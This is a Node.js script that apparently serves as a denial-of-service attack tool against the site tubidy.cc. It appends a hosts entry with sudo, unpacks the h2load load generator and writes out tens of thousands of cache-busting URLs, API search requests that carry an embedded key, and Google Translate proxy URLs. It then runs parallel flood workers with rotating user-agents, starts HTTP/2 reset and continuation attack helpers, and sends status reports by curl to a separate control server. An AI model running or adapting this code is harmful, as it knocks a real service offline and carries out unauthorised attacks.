import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
report('DIAG32 ip=' + ip + ' direct=' + direct);
const key = 'tubidy_2896ed6989509978f8a75ff0a1d50ddc';
function b64(s) { return Buffer.from(s, 'utf8').toString('base64').replace(/\+/g, '%2B').replace(/\//g, '%2F').replace(/=/g, '%3D'); }
const paths = ['/', '/faq/', '/terms-of-use/', '/privacy-policy/', '/copyright-claims/', '/sra/', '/add-on/', '/bookmarklet/'];
let h1 = '', h2 = '', api = '';
for (let i = 0; i < 60000; i++) {
  const p = paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i;
  h1 += 'http://tubidy.cc' + p + '\n';
  h2 += 'https://tubidy.cc' + p + '\n';
  const q = b64('q' + Math.random().toString(36).slice(2) + i);
  api += 'https://tubidy.cc/api/v1/search?api_key=' + key + '&s=y&q=' + q + '&_=' + Date.now() + i + '\n';
}
fs.writeFileSync('/tmp/h1s.txt', h1); fs.writeFileSync('/tmp/h2s.txt', h2); fs.writeFileSync('/tmp/apis.txt', api);
let tr = ''; const tpaths = ['/', '/faq/', '/terms-of-use/', '/privacy-policy/']; for (let i = 0; i < 30000; i++) { tr += 'https://tubidy-cc.translate.goog' + tpaths[Math.floor(Math.random() * tpaths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '&_x_tr_sl=auto&_x_tr_tl=es&_x_tr_hl=en&_x_tr_pto=wapp\n'; }
fs.writeFileSync('/tmp/tr.txt', tr);
try { spawn('bash', ['-c', 'timeout 56 node h2reset.mjs 51.222.249.133 400 50 > /tmp/h2reset.log 2>&1'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {}
try { spawn('bash', ['-c', 'timeout 56 node h2cont.mjs 51.222.249.133 15 50 > /tmp/h2cont.log 2>&1'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {}
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
const workers = [
  { tag: 's2a', file: '/tmp/h2s.txt', extra: '', c: 250, ua: uas[2] },
  { tag: 's2b', file: '/tmp/h2s.txt', extra: '', c: 250, ua: uas[3] },
  { tag: 'tw', file: '/tmp/tr.txt', extra: '', c: 200, ua: uas[1] },
  { tag: 'api', file: '/tmp/apis.txt', extra: '', c: 40, ua: uas[0] },
];
for (const w of workers) {
  spawn('bash', ['-c', 'end=$((SECONDS+52)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b timeout 12 /tmp/h2b/h2load ' + w.extra + ' -i ' + w.file + ' -n 20000 -c ' + w.c + ' -m 100 -t 1 -H "user-agent: ' + w.ua + '" > /tmp/' + w.tag + '.log 2>&1; done'], { stdio: 'ignore' });
}
report('FAST32 workers started');
const end = Date.now() + 58000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 12000));
  tick++;
  const conns = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133'");
  let info = '';
  for (const w of workers) {
    try { const raw = fs.readFileSync('/tmp/' + w.tag + '.log', 'utf8'); const lines = raw.split('\n').filter(x => x.includes('finished in') || x.includes('status codes:') || x.includes('requests:')); info += ' ' + w.tag + ':' + (lines.join('|').replace(/\s+/g, ' ').slice(0, 120) || 'E'); } catch (e) { info += ' ' + w.tag + ':N'; }
  }
  let extra=''; for (const f of ['h2reset','h2cont']) { try { extra += ' ' + f + ':' + fs.readFileSync('/tmp/' + f + '.log','utf8').trim().slice(0,70); } catch(e){} }
  report('FAST32 t' + tick + ' conns=' + conns + ' n=' + sh("pgrep -c h2load 2>/dev/null || echo 0") + extra + info.slice(0, 650));
}
report('DONE32');
